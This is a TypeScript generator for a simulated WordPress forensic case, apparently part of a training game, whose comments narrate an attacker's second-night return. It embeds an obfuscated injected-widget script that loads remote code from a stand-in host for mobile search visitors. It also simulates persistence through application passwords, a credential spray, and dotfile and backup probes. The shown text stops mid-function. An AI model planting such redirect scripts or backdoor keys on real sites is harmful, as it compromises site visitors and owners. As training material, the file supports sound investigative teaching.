/**
 * Case image "plugin-night-day-after": the morning after the Plugin Night case was closed.
 * The same server (RocketStack's marketing site rs-mkt-web01), the same WordPress copy and the
 * same database, collected again on Tuesday 24 November 2026, mounted read-only at
 * /cases/plugin-night-day-after. EVIDENCE ONLY: it ships to the browser, so nothing here names
 * an answer; the questions and answers live in src/lib/missions/rooms/pluginNightDayAfter.ts.
 *
 * It is built FROM the first case's image and generators (pluginNight.ts), so the site's files,
 * the database rows and the system logs continue that night's exactly: the weekly auth.log and
 * the daily syslog.1 hold the first night's lines, then the cleanup, then the second night.
 *
 * The story in the data (UTC):
 *  Monday 23 November, after the first case's snapshot (09:38:20)
 *   - 10:19-10:23 203.0.113.140, still holding the stack-support login cookie, opens the
 *     pixelharbor-dev profile in wp-admin and creates an application password for it (10:21:07),
 *     then tests it once with curl over HTTP Basic authentication (10:22:30).
 *   - 12:40-13:45 the cleanup over SSH (auth.log sudo lines, rs-ops's .bash_history): crontab
 *     removed 12:52:10, shell deleted 12:54:03, nginx deny rule 12:58, stack-support deleted
 *     13:03:20, footer.php restored 13:10:44, Starboard Forms 2.4.2 13:14, new salts and database
 *     password 13:20:31, new administrator passwords 13:22, php-fpm restart 13:24; hosting's
 *     mu-plugin headers change (HOST-2211) 13:31:05.
 *   - 15:02 the old cookie is refused (302 to the login page). 15:39-15:41 Pixel Harbor logs in
 *     from its office and adds its own monitoring key, which reads the plugin list hourly.
 *  Tuesday 24 November
 *   - 01:47-01:48 198.51.100.169 knocks on the old doors: the shell's path (403, the new rule)
 *     and wp-login.php (a failed login, 200).
 *   - 01:52-02:20 the same address uses the pixelharbor-dev application password over the REST
 *     API: reads the sidebars, adds a Custom HTML widget (custom_html-3) to footer-3 whose script
 *     loads a page from cdn-pagestats.example for phones arriving from a search engine (01:55:12),
 *     then lists the administrators and adds a second key to rs-webadmin (02:19:44).
 *   - 04:30 a REST sprayer guesses Basic credentials for several users (401s).
 *   - 08:36-08:52 the marketing manager uploads an image and edits a post (legitimate).
 *   - 09:12:40 hosting snapshots the disk; 09:20:05 the three tables are dumped.
 */
import type { MachineDir, MachineFile, MachineImage } from "@/lib/machine/types";
import { phpSerialize, type PhpValue, type WpDbRecords, type WpMetaRow, type WpOptionRow } from "@/lib/machine/tools/wp";
import { buildPluginNight, PLUGIN_NIGHT_CONTINUE as PN } from "./pluginNight";

const BASE1 = "/cases/plugin-night";
const BASE = "/cases/plugin-night-day-after";
const { SITE, SERVER_IP, WP_UA, HOST, DOCROOT, THEME, OFFICE_IP, MON_IP, ALVAREZ_UA, B_BROWSER } = PN;

// ─── Seeded randomness and time ──────────────────────────────────────────────

function mulberry32(seed: number) {
  let a = seed >>> 0;
  return () => {
    a = (a + 0x6d2b79f5) >>> 0;
    let t = a;
    t = Math.imul(t ^ (t >>> 15), t | 1);
    t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}

const MON = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"];
const p2 = (n: number) => String(n).padStart(2, "0");
const D23 = (h: number, m: number, s = 0, ms = 0) => Date.UTC(2026, 10, 23, h, m, s, ms);
const D24 = (h: number, m: number, s = 0, ms = 0) => Date.UTC(2026, 10, 24, h, m, s, ms);
const iso = (ms: number) => new Date(ms).toISOString().replace(/\.\d{3}Z$/, "Z");
const isoNs = (ms: number, ns: string) => new Date(Math.floor(ms / 1000) * 1000).toISOString().replace(/\.000Z$/, `.${ns}Z`);
const clf = (ms: number) => { const d = new Date(ms); return `${p2(d.getUTCDate())}/${MON[d.getUTCMonth()]}/${d.getUTCFullYear()}:${p2(d.getUTCHours())}:${p2(d.getUTCMinutes())}:${p2(d.getUTCSeconds())} +0000`; };
const syslogStamp = (ms: number) => { const d = new Date(ms); return `${MON[d.getUTCMonth()]} ${String(d.getUTCDate()).padStart(2, " ")} ${p2(d.getUTCHours())}:${p2(d.getUTCMinutes())}:${p2(d.getUTCSeconds())}`; };
const errStamp = (ms: number) => { const d = new Date(ms); return `${d.getUTCFullYear()}/${p2(d.getUTCMonth() + 1)}/${p2(d.getUTCDate())} ${p2(d.getUTCHours())}:${p2(d.getUTCMinutes())}:${p2(d.getUTCSeconds())}`; };
const fpmStamp = (ms: number) => { const d = new Date(ms); return `${p2(d.getUTCDate())}-${MON[d.getUTCMonth()]}-${d.getUTCFullYear()} ${p2(d.getUTCHours())}:${p2(d.getUTCMinutes())}:${p2(d.getUTCSeconds())}`; };
const unix = (ms: number) => Math.floor(ms / 1000);

// ─── Moments ─────────────────────────────────────────────────────────────────

const SNAP1 = PN.SNAPSHOT;               // the first case's snapshot, 23 Nov 09:38:20
const ROT2 = D24(0, 3, 41);              // nginx log rotation
const SNAP2 = D24(9, 12, 40);            // this case's snapshot
const DUMP2 = D24(9, 20, 5);             // this case's database dump

const OLD_OP = "203.0.113.140";          // the first night's operator (curl, then Firefox)
const C_IP = "198.51.100.169";           // the second night
const PH_IP = "192.0.2.205";             // Pixel Harbor Studio's office and monitor
const SPRAY_IP = "203.0.113.58";
const PH_UA = "PixelHarbor-SiteCheck/2.3 (+https://pixelharbor.example/sitecheck)";
const PH_BROWSER = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15";
const C_UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36";
const IPHONE = "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1";
const SHELL_URI = "/wp-content/uploads/starboard-forms/2026/11/img-cache-5c1e.php";

const T_KEY = D23(10, 21, 7);            // the attacker's key on pixelharbor-dev
const T_KEYTEST = D23(10, 22, 30);       // its first (and recorded) use
const T_PHKEY = D23(15, 41, 26);         // Pixel Harbor's own key
const T_PHFIRST = D23(16, 5, 14);        // its first use
const T_WIDGET = D24(1, 55, 12);         // custom_html-3 added
const T_SPARE = D24(2, 19, 44);          // the second key, on rs-webadmin
const T_UPLOAD2 = D24(8, 41, 52);        // marketing's image

/** Cleanup moments (23 Nov), as auth.log's sudo lines and the file times record them. */
const CLEAN = {
  login: D23(12, 40, 5), crontab: D23(12, 52, 10), rm: D23(12, 54, 3), vi: D23(12, 57, 2), nginxSaved: D23(12, 58, 31), nginxT: D23(12, 58, 40), reload: D23(12, 58, 44),
  deluser: D23(13, 3, 20), footer: D23(13, 10, 44), update: D23(13, 14, 2), mysql: D23(13, 16, 30), wpconfigVi: D23(13, 17, 50), wpconfig: D23(13, 20, 31),
  reset: D23(13, 22, 40), fpm: D23(13, 24, 10), mu: D23(13, 31, 5), check: D23(13, 36, 12), list: D23(13, 37, 40), logout: D23(13, 45, 30),
};

/** The widget's script: for phones and tablets arriving from a search engine, it loads a page from elsewhere. */
const LOADER = "https://cdn-pagestats.example/s/rs.js";
const WIDGET_JS = `<script>(function(){var u=navigator.userAgent||"",r=document.referrer||"";if(!/Android|iPhone|iPad|Mobile/i.test(u))return;if(!/google\\.|bing\\.|duckduckgo\\.|yahoo\\./i.test(r))return;var s=document.createElement("script");s.async=true;s.src=String.fromCharCode(${[...LOADER].map(c => c.charCodeAt(0)).join(",")});document.head.appendChild(s);})();</script>`;
/** What the widget adds to every page once it is in footer-3 (its section wrapper and the script). */
const WIDGET_BYTES = `<section id="custom_html-3" class="widget_text widget widget_custom_html"><div class="textwidget custom-html-widget">${WIDGET_JS}</div></section>`.length;

// ─── Access logs ─────────────────────────────────────────────────────────────

interface Line { t: number; seq: number; line: string }

const SEARCH = /^https:\/\/(www\.google\.com|www\.bing\.com|duckduckgo\.com)\//;
const MOBILE = /iPhone|Android|iPad|Mobile/;

/** The size of a REST body as WP_REST_Server sends it: wp_json_encode() with no flags, so "/" becomes "\/". */
const restBytes = (body: unknown) => JSON.stringify(body).replace(/\//g, "\\/").length;
/** WordPress REST error bodies, as wp_authenticate_application_password() words them. */
const restError = (code: string, message: string, status: number) => restBytes({ code, message, data: { status } });
/** Since 6.7 every "self" link carries targetHints with the methods the current user may use. */
const SELF_HINTS = { allow: ["GET", "POST", "PUT", "PATCH", "DELETE"] };
const restGmt = (sec: number) => new Date(sec * 1000).toISOString().slice(0, 19);
/**
 * WP_REST_Application_Passwords_Controller::prepare_item_for_response() in the edit context:
 * uuid, app_id, name, created and last_used as gmdate('Y-m-d\TH:i:s'), last_ip, the chunked
 * plain password only in the 201 of a creation, and a self link.
 */
const appPwItem = (uid: number, k: { uuid: string; name: string; created: number; lastUsed: number | null; lastIp: string | null }, created201 = false) => ({
  uuid: k.uuid, app_id: "", name: k.name, created: restGmt(k.created), last_used: k.lastUsed ? restGmt(k.lastUsed) : null, last_ip: k.lastIp,
  ...(created201 ? { password: "xxxx xxxx xxxx xxxx xxxx xxxx" } : {}),
  _links: { self: [{ href: `${SITE}/wp-json/wp/v2/users/${uid}/application-passwords/${k.uuid}`, targetHints: SELF_HINTS }] },
});
const KEY_PH_DEPLOY = { uuid: "6f1c2a9e-4b7d-4e83-9c05-1d8a7b3e52f4", name: "PH Deploy", created: unix(T_KEY), lastUsed: unix(T_KEYTEST), lastIp: OLD_OP };
const KEY_PH_SITECHECK = { uuid: "a3e90b41-25c6-4f7a-8d1e-7c4b60f9d238", name: "PH SiteCheck", created: unix(T_PHKEY), lastUsed: unix(T_PHFIRST), lastIp: PH_IP };
const KEY_SPARE = { uuid: "e8b47d03-9a21-4c6f-b5d2-3f0a91c7e6ab", name: "Site Health Sync", created: unix(T_SPARE), lastUsed: null, lastIp: null };
/**
 * WP_REST_Widgets_Controller's 201 for the new widget (edit context): rendered (the widget in the
 * sidebar's wrapper), rendered_form (WP_Widget_Custom_HTML::form(), the content esc_textarea()'d),
 * instance.encoded (base64 of the serialized instance), instance.hash (wp_hash, 32 hex),
 * instance.raw (custom_html has show_instance_in_rest) and four links.
 */
const WIDGET_201_BYTES = (() => {
  const content = WIDGET_JS, n = 3, id = `custom_html-${n}`, R = `${SITE}/wp-json/wp/v2`;
  const escTextarea = (s: string) => s.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;").replace(/'/g, "&#039;");
  const serialized = `a:2:{s:5:"title";s:0:"";s:7:"content";s:${content.length}:"${content}";}`;
  return restBytes({
    id, id_base: "custom_html", sidebar: "footer-3",
    rendered: `<section id="${id}" class="widget_text widget widget_custom_html"><div class="textwidget custom-html-widget">${content}</div></section>`,
    rendered_form: `<input id="widget-custom_html-${n}-title" name="widget-custom_html[${n}][title]" class="title sync-input" type="hidden" value="">\n\t\t<textarea id="widget-custom_html-${n}-content" name="widget-custom_html[${n}][content]" class="content sync-input" hidden>${escTextarea(content)}</textarea>`,
    instance: { encoded: "x".repeat(4 * Math.ceil(serialized.length / 3)), hash: "0".repeat(32), raw: { title: "", content } },
    _links: { self: [{ href: `${R}/widgets/${id}`, targetHints: SELF_HINTS }], collection: [{ href: `${R}/widgets` }], about: [{ embeddable: true, href: `${R}/widget-types/custom_html` }], "https://api.w.org/sidebar": [{ href: `${R}/sidebars/footer-3` }] },
  });
})();
const E401_USER = restError("invalid_username", "<strong>Error:</strong> Unknown username. Check again or try your email address.", 401);
const E401_PASS = restError("incorrect_password", "The provided password is an invalid application password.", 401);

function buildDay2(seed: number) {
  const rnd = mulberry32(seed);
  const int = (a: number, b: number) => a + Math.floor(rnd() * (b - a + 1));
  const pick = <X,>(xs: readonly X[]) => xs[Math.floor(rnd() * xs.length)];
  const wpick = <X,>(xs: readonly (readonly [X, number])[]) => { const tot = xs.reduce((a, [, w]) => a + w, 0); let r = rnd() * tot; for (const [x, w] of xs) { r -= w; if (r < 0) return x; } return xs[xs.length - 1][0]; };
  const vary = (n: number, pct = 0.03) => Math.round(n * (1 + (rnd() * 2 - 1) * pct));

  const access: Line[] = [], errors: Line[] = [], fpm: Line[] = [];
  let seq = 0;
  const RESERVED = new Set([SERVER_IP, OLD_OP, C_IP, PH_IP, SPRAY_IP, OFFICE_IP, "192.0.2.233", "198.51.100.212", "192.0.2.214", "198.51.100.77"]);
  const randIp = () => { for (;;) { const ip = `${pick(["192.0.2", "198.51.100", "203.0.113"])}.${int(11, 254)}`; if (!RESERVED.has(ip)) return ip; } };
  const req = (t: number, ip: string, user: string, method: string, uri: string, proto: string, status: number, bytes: number, ref: string, ua: string) =>
    access.push({ t, seq: seq++, line: `${ip} - ${user} [${clf(t)}] "${method} ${uri} ${proto}" ${status} ${bytes} "${ref}" "${ua}"` });
  // nginx's connection counter lives in shared memory and survives the 12:58 reload; the reload
  // started new worker processes, so the error log names new worker PIDs.
  const connNo = (t: number) => 61540 + Math.floor((t - ROT2) / 1000 * 0.57) + int(0, 2);
  const WORKERS = [48211, 48212];
  const err = (t: number, msg: string, ip: string, request: string, extra = "") => {
    const upstream = extra.startsWith(", upstream:") ? extra : "", referrer = extra.startsWith(", referrer:") ? extra : "";
    const w = pick(WORKERS);
    errors.push({ t, seq: seq++, line: `${errStamp(t)} [error] ${w}#${w}: *${connNo(t)} ${msg}, client: ${ip}, server: www.rocketstack.io, request: "${request}"${upstream}, host: "www.rocketstack.io"${referrer}` });
  };
  const fpmLog = (t: number, level: "NOTICE" | "WARNING", msg: string) => fpm.push({ t, seq: seq++, line: `[${fpmStamp(t)}] ${level}: ${msg}` });
  const FPM_SOCK = "fastcgi://unix:/run/php/php8.1-fpm.sock:";

  let lastCron = 0;
  const maybeCron = (t: number) => {
    if (t - lastCron < 60_000 || rnd() < 0.35) return;
    lastCron = t;
    const at = t + int(30, 400);
    const stamp = `${Math.floor(at / 1000)}.${String(int(1000000, 9999999))}${String(int(100000000000000, 999999999999999))}`;
    req(at + int(5, 40), SERVER_IP, "-", "POST", `/wp-cron.php?doing_wp_cron=${stamp}`, "HTTP/1.1", rnd() < 0.62 ? 499 : 200, 0, "-", WP_UA);
  };

  // ── customers ──
  const { ASSETS, IMG, PAGES, BROWSERS, REFERERS } = PN;
  type Page = (typeof PAGES)[number];
  const PAGE_BY_PATH = new Map(PAGES.map(p => [p.path, p]));
  const ASSET_SET = [ASSETS.blockCss, ASSETS.themeCss, ASSETS.jq, ASSETS.jqm, ASSETS.app, ASSETS.logo];
  const pageUrl = (p: string) => `${SITE}${p}`;
  const sizeAt = (base: number, t: number) => vary(base) + (t > T_WIDGET ? WIDGET_BYTES : 0);
  const visitPage = (t: number, ip: string, ua: string, page: Page, ref: string, first: boolean): number => {
    req(t, ip, "-", "GET", page.path, "HTTP/2.0", 200, sizeAt(page.size, t), ref, ua);
    maybeCron(t);
    if (page.path.startsWith("/customers/") && page.path !== "/customers/") {
      err(t, `FastCGI sent in stderr: "PHP message: PHP Warning:  Undefined array key "logo_alt" in ${DOCROOT}${THEME}/template-parts/customer-card.php on line 27" while reading response header from upstream`, ip, `GET ${page.path} HTTP/2.0`, `, upstream: "${FPM_SOCK}"`);
    }
    let at = t;
    const here = pageUrl(page.path);
    if (first) {
      for (const [uri, size] of ASSET_SET) { at += int(20, 260); req(at, ip, "-", "GET", uri, "HTTP/2.0", 200, size, here, ua); }
      at += int(30, 300); req(at, ip, "-", "GET", ASSETS.font[0], "HTTP/2.0", 200, ASSETS.font[1], `${SITE}${ASSETS.themeCss[0]}`, ua);
      if (rnd() < 0.55) { at += int(100, 900); req(at, ip, "-", "GET", ASSETS.fav[0], "HTTP/2.0", 200, ASSETS.fav[1], here, ua); }
      if (/iPhone/.test(ua) && rnd() < 0.5) {
        for (const icon of ["/apple-touch-icon-precomposed.png", "/apple-touch-icon.png"]) {
          at += int(50, 400);
          req(at, ip, "-", "GET", icon, "HTTP/2.0", 404, 125, "-", ua);
          err(at, `open() "${DOCROOT}${icon}" failed (2: No such file or directory)`, ip, `GET ${icon} HTTP/2.0`);
        }
      }
    }
    if (page.form) {
      at += int(20, 200); req(at, ip, "-", "GET", ASSETS.sbfCss[0].replace("2.4.1", "2.4.2"), "HTTP/2.0", 200, ASSETS.sbfCss[1], here, ua);
      at += int(20, 200); req(at, ip, "-", "GET", ASSETS.sbfJs[0].replace("2.4.1", "2.4.2"), "HTTP/2.0", 200, ASSETS.sbfJs[1], here, ua);
    }
    for (const k of page.imgs) { at += int(40, 700); req(at, ip, "-", "GET", IMG[k][0], "HTTP/2.0", 200, IMG[k][1], here, ua); }
    return at;
  };
  const formSubmit = (t: number, ip: string, ua: string, path: string) => {
    req(t, ip, "-", "POST", "/wp-json/starboard-forms/v1/submit", "HTTP/2.0", 200, 61, pageUrl(path), ua);
    const at = t + int(300, 900);
    req(at, ip, "-", "GET", `${path}?sbf_sent=1`, "HTTP/2.0", 200, sizeAt(PAGE_BY_PATH.get(path)!.size, at), pageUrl(path), ua);
    return at;
  };
  const HOURLY = [86, 70, 61, 55, 69, 108, 168, 233, 292, 281];
  const pagesW = PAGES.map(p => [p, p.w] as const);
  for (let h = 0; h < 10; h++) {
    for (let n = 0; n < HOURLY[h]; n++) {
      const t0 = D24(h, 0) + Math.floor(rnd() * 3600_000);
      if (t0 < ROT2 + 2000 || t0 > SNAP2 - 60_000) continue;
      const ip = randIp(), ua = wpick(BROWSERS);
      let ref = wpick(REFERERS);
      let page = wpick(pagesW);
      if (ref === "https://docs.rocketstack.io/") page = pick([PAGE_BY_PATH.get("/pricing/")!, PAGE_BY_PATH.get("/changelog/")!, PAGE_BY_PATH.get("/")!]);
      let at = visitPage(t0, ip, ua, page, ref, true);
      // From 01:55:12 the footer widget sends a phone or tablet that arrived from a search engine elsewhere: no second page.
      const sent = t0 > T_WIDGET && SEARCH.test(ref) && MOBILE.test(ua);
      const more = sent ? 0 : wpick([[0, 38], [1, 30], [2, 20], [3, 12]] as const);
      for (let k = 0; k < more; k++) {
        const prev = page;
        page = rnd() < 0.18 ? PAGE_BY_PATH.get("/contact/")! : wpick(pagesW);
        if (page === prev) continue;
        ref = pageUrl(prev.path);
        at = visitPage(at + int(8_000, 140_000), ip, ua, page, ref, false);
        if (page.form && rnd() < 0.3) at = formSubmit(at + int(30_000, 160_000), ip, ua, page.path);
      }
    }
  }

  // ── bots ──
  const { BOTS, BLOG } = PN;
  const SITEMAPS = ["/robots.txt", "/sitemap_index.xml", "/page-sitemap.xml", "/post-sitemap.xml", "/category-sitemap.xml"];
  const bot = (ua: string, ips: string[], every: [number, number], sitemapShare = 0.08, imgShare = 0.1) => {
    for (let t = ROT2 + 60_000 + int(0, every[1] * 1000); t < SNAP2; t += int(every[0], every[1]) * 1000) {
      const ip = pick(ips), r = rnd();
      if (r < sitemapShare) { const sm = pick(SITEMAPS); req(t, ip, "-", "GET", sm, "HTTP/1.1", 200, sm === "/robots.txt" ? 167 : int(900, 4200), "-", ua); maybeCron(t); continue; }
      if (r < sitemapShare + imgShare) { const k = pick(Object.keys(IMG) as (keyof typeof IMG)[]); req(t, ip, "-", "GET", IMG[k][0], "HTTP/1.1", 200, IMG[k][1], "-", ua); continue; }
      if (r < sitemapShare + imgShare + 0.03) { req(t, ip, "-", "GET", "/feed/", "HTTP/1.1", 200, int(18000, 21000), "-", ua); continue; }
      if (r < sitemapShare + imgShare + 0.045) { req(t, ip, "-", "GET", "/wp-json/", "HTTP/1.1", 200, int(38500, 38900), "-", ua); continue; }
      const p = pick(PAGES);
      req(t, ip, "-", "GET", p.path, "HTTP/1.1", 200, sizeAt(p.size, t), "-", ua);
      maybeCron(t);
    }
  };
  bot(BOTS.google, ["192.0.2.83", "192.0.2.67", "192.0.2.70"], [25, 70]);
  bot(BOTS.googleMobile, ["192.0.2.83", "192.0.2.70"], [60, 160]);
  bot(BOTS.bing, ["198.51.100.31", "198.51.100.33"], [70, 170]);
  bot(BOTS.ahrefs, ["203.0.113.81"], [80, 200], 0.05, 0.02);
  bot(BOTS.semrush, ["203.0.113.97", "203.0.113.98"], [90, 260], 0.05, 0.02);
  bot(BOTS.yandex, ["198.51.100.120"], [240, 600]);
  bot(BOTS.apple, ["192.0.2.135"], [400, 900]);
  bot(BOTS.gpt, ["198.51.100.151", "198.51.100.152"], [200, 520], 0.04, 0);
  for (let t = ROT2 + 300_000; t < SNAP2; t += int(1500, 4200) * 1000) req(t, pick(["192.0.2.201", "203.0.113.230"]), "-", "GET", pick(BLOG)[0], "HTTP/1.1", 200, int(17000, 24000), "-", rnd() < 0.5 ? BOTS.facebook : BOTS.linkedin);
  for (let t = ROT2 + 120_000; t < SNAP2; t += int(1700, 1900) * 1000) req(t, "198.51.100.88", "-", "GET", "/feed/", "HTTP/1.1", rnd() < 0.7 ? 304 : 200, rnd() < 0.7 ? 0 : int(18000, 21000), "-", BOTS.feedly);
  for (let k = 0; k < 110; k++) {
    const t = ROT2 + Math.floor(rnd() * (SNAP2 - ROT2));
    req(t, randIp(), "-", "GET", pick(["/", "/pricing/", "/blog/", "/robots.txt"]), "HTTP/1.1", 301, PN.nginxPage("301 Moved Permanently"), "-", pick([BOTS.ahrefs, BROWSERS[0][0], BOTS.semrush]));
  }

  // ── monitoring ──
  for (let t = ROT2 + 61_000; t < SNAP2; t += 300_000) req(t + int(0, 900), pick(["192.0.2.140", "198.51.100.199"]), "-", "HEAD", "/", "HTTP/1.1", 200, 0, "-", BOTS.uptime);
  for (let t = ROT2 + 15_000; t < SNAP2; t += 60_000) req(t + int(0, 120), MON_IP, "-", "GET", "/healthz", "HTTP/1.1", 200, 3, "-", BOTS.blackbox);
  // Pixel Harbor's monitor: its application password, every hour at :05, reading the plugin list.
  for (let h = 0; h < 10; h++) {
    const t = D24(h, 5, 14) + int(0, 3000);
    if (t < SNAP2) req(t, PH_IP, "pixelharbor-dev", "GET", "/wp-json/wp/v2/plugins?context=edit", "HTTP/1.1", 200, int(7410, 7460), "-", PH_UA);
  }

  // ── scanners and noise ──
  {
    // 00:52 a dotfile and backup probe: the dotfile rule answers 403 and logs it
    const ip = "192.0.2.233", ua = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36";
    let t = D24(0, 52, 10);
    for (const [u, s, b] of [["/.env", 403, PN.nginxPage("403 Forbidden")], ["/.git/HEAD", 403, PN.nginxPage("403 Forbidden")], ["/wp-config.php.save", 404, 13871], ["/wp-config.old", 404, 13871], ["/.vscode/sftp.json", 403, PN.nginxPage("403 Forbidden")], ["/backup.sql", 404, 13871], ["/wp-content/uploads/wp-file-manager-pro/fm_backup/", 404, 13871]] as [string, number, number][]) {
      req(t, ip, "-", "GET", u, "HTTP/1.1", s, b, "-", ua);
      if (s === 403) err(t, "access forbidden by rule", ip, `GET ${u} HTTP/1.1`);
      t += int(400, 1500);
    }
  }
  {
    // 03:31 a plugin-readme sweep (reads only)
    const ip = "198.51.100.212", ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36";
    let t = D24(3, 31, 6);
    const sizes: Record<string, number> = { ...PN.INSTALLED_README, "starboard-forms": SBF_README_242.length };
    for (const slug of ["contact-form-7", "elementor", "starboard-forms", "wordpress-seo", "woocommerce", "wpforms-lite", "akismet", "litespeed-cache", "redirection", "wp-file-manager", "forminator", "wp-mail-smtp"]) {
      req(t, ip, "-", "GET", `/wp-content/plugins/${slug}/readme.txt`, "HTTP/1.1", sizes[slug] ? 200 : 404, sizes[slug] ?? 13871, "-", ua);
      t += int(300, 800);
    }
  }
  {
    // 04:30 a sprayer guessing HTTP Basic credentials against the REST API: every request 401
    const ua = "Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 6.1; Trident/5.0)";
    let t = D24(4, 30, 2);
    for (const user of ["admin", "rs-webadmin", "administrator", "pixelharbor-dev", "j-alvarez", "wordpress", "rs-webadmin", "admin", "pixelharbor-dev", "editor", "rocketstack", "rs-webadmin"]) {
      const known = ["rs-webadmin", "pixelharbor-dev"].includes(user);
      req(t, SPRAY_IP, user, "GET", "/wp-json/wp/v2/users/me", "HTTP/1.1", 401, known ? E401_PASS : E401_USER, "-", ua);
      t += int(4000, 9000);
    }
  }
  {
    // 05:44 xmlrpc.php system.multicall
    const ip = "192.0.2.214", ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36";
    let t = D24(5, 44, 19);
    for (let k = 0; k < 16; k++) { req(t, ip, "-", "POST", "/xmlrpc.php", "HTTP/1.1", 200, int(408, 3950), "-", ua); t += int(2500, 6000); }
  }

  // ── the second night (198.51.100.169) ──
  {
    const U = "pixelharbor-dev";
    req(D24(1, 47, 10), C_IP, "-", "GET", "/", "HTTP/1.1", 200, sizeAt(28420, D24(1, 47, 10)), "-", C_UA);
    req(D24(1, 47, 31), C_IP, "-", "POST", SHELL_URI, "HTTP/1.1", 403, PN.nginxPage("403 Forbidden"), "-", C_UA);
    err(D24(1, 47, 31), "access forbidden by rule", C_IP, `POST ${SHELL_URI} HTTP/1.1`);
    req(D24(1, 48, 2), C_IP, "-", "GET", "/wp-login.php", "HTTP/1.1", 200, 4893, "-", C_UA);
    req(D24(1, 48, 19), C_IP, "-", "POST", "/wp-login.php", "HTTP/1.1", 200, 5143, `${SITE}/wp-login.php`, C_UA);
    req(D24(1, 52, 40), C_IP, U, "GET", "/wp-json/wp/v2/users/me?context=edit", "HTTP/1.1", 200, 2398, "-", C_UA);
    req(D24(1, 53, 5), C_IP, U, "GET", "/wp-json/wp/v2/sidebars?context=edit", "HTTP/1.1", 200, 1874, "-", C_UA);
    req(D24(1, 53, 41), C_IP, U, "GET", "/wp-json/wp/v2/widgets?sidebar=footer-3&context=edit", "HTTP/1.1", 200, 2911, "-", C_UA);
    req(T_WIDGET, C_IP, U, "POST", "/wp-json/wp/v2/widgets", "HTTP/1.1", 201, WIDGET_201_BYTES, "-", C_UA);
    req(D24(1, 56, 2), C_IP, "-", "GET", "/pricing/", "HTTP/2.0", 200, sizeAt(21930, D24(1, 56, 2)), "https://www.google.com/", IPHONE);
    req(D24(2, 18, 57), C_IP, U, "GET", "/wp-json/wp/v2/users?context=edit&roles=administrator", "HTTP/1.1", 200, 6841, "-", C_UA);
    req(T_SPARE, C_IP, U, "POST", "/wp-json/wp/v2/users/1/application-passwords", "HTTP/1.1", 201, restBytes(appPwItem(1, KEY_SPARE, true)), "-", C_UA);
    req(D24(2, 20, 10), C_IP, U, "GET", "/wp-json/wp/v2/users/1/application-passwords", "HTTP/1.1", 200, restBytes([appPwItem(1, KEY_SPARE)]), "-", C_UA);
  }

  // ── the marketing manager (legitimate, with yesterday afternoon's login cookie) ──
  {
    const ip = OFFICE_IP, ua = ALVAREZ_UA, A = `${SITE}/wp-admin/`, E = `${SITE}/wp-admin/post.php?post=2296&action=edit`;
    req(D24(8, 36, 15), ip, "-", "GET", "/wp-admin/", "HTTP/2.0", 200, 52107, "-", ua);
    req(D24(8, 36, 49), ip, "-", "GET", "/wp-admin/edit.php", "HTTP/2.0", 200, 41993, A, ua);
    req(D24(8, 37, 10), ip, "-", "GET", "/wp-admin/post.php?post=2296&action=edit", "HTTP/2.0", 200, 61702, `${SITE}/wp-admin/edit.php`, ua);
    for (const q of ["/wp-json/wp/v2/types?context=view&_locale=user", "/wp-json/wp/v2/users/me?_locale=user", "/wp-json/wp/v2/settings?_locale=user"]) req(D24(8, 37, 12) + int(0, 900), ip, "-", "GET", q, "HTTP/2.0", 200, int(900, 7400), E, ua);
    for (let t = D24(8, 37, 30); t < D24(8, 52, 0); t += 15_000 + int(0, 400)) req(t, ip, "-", "POST", "/wp-admin/admin-ajax.php", "HTTP/2.0", 200, int(63, 140), E, ua);
    req(T_UPLOAD2, ip, "-", "POST", "/wp-json/wp/v2/media?_locale=user", "HTTP/2.0", 201, 3420, E, ua);
    req(D24(8, 49, 3), ip, "-", "POST", "/wp-json/wp/v2/posts/2296?_locale=user", "HTTP/2.0", 200, 6380, E, ua);
  }

  // ── PHP-FPM ──
  fpmLog(ROT2, "NOTICE", "error log file re-opened");
  let child = 52230;
  for (let t = ROT2 + int(20, 60) * 60_000; t < SNAP2; t += int(35, 70) * 60_000) {
    fpmLog(t, "NOTICE", `[pool www] child ${child + int(1, 400)} exited with code 0 after ${int(2400, 7900)}.${String(int(0, 999999)).padStart(6, "0")} seconds from start`);
    fpmLog(t, "NOTICE", `[pool www] child ${child + 500 + int(0, 40)} started`);
    child += 60;
  }
  for (const t of [D24(7, 38, 40), D24(8, 21, 5)]) fpmLog(t, "WARNING", `[pool www] seems busy (you may need to increase pm.start_servers, or pm.min/max_spare_servers), spawning 8 children, there are 0 idle, and ${int(9, 11)} total children`);

  const sorted = (xs: Line[]) => xs.filter(l => l.t >= ROT2 && l.t < SNAP2).sort((a, b) => a.t - b.t || a.seq - b.seq).map(l => l.line);
  return { access: sorted(access), errors: sorted(errors), fpm: sorted(fpm) };
}

/**
 * The afternoon of 23 November, as the collector cut it out of access.log.1: every line after
 * 09:38:20 that touches wp-login.php, /wp-admin/, /wp-json/ or xmlrpc.php (README.txt).
 */
function buildExtract(seed: number): string[] {
  const rnd = mulberry32(seed);
  const int = (a: number, b: number) => a + Math.floor(rnd() * (b - a + 1));
  const pick = <X,>(xs: readonly X[]) => xs[Math.floor(rnd() * xs.length)];
  const out: Line[] = [];
  let seq = 0;
  const req = (t: number, ip: string, user: string, method: string, uri: string, proto: string, status: number, bytes: number, ref: string, ua: string) =>
    out.push({ t, seq: seq++, line: `${ip} - ${user} [${clf(t)}] "${method} ${uri} ${proto}" ${status} ${bytes} "${ref}" "${ua}"` });
  const END = D24(0, 3, 41);
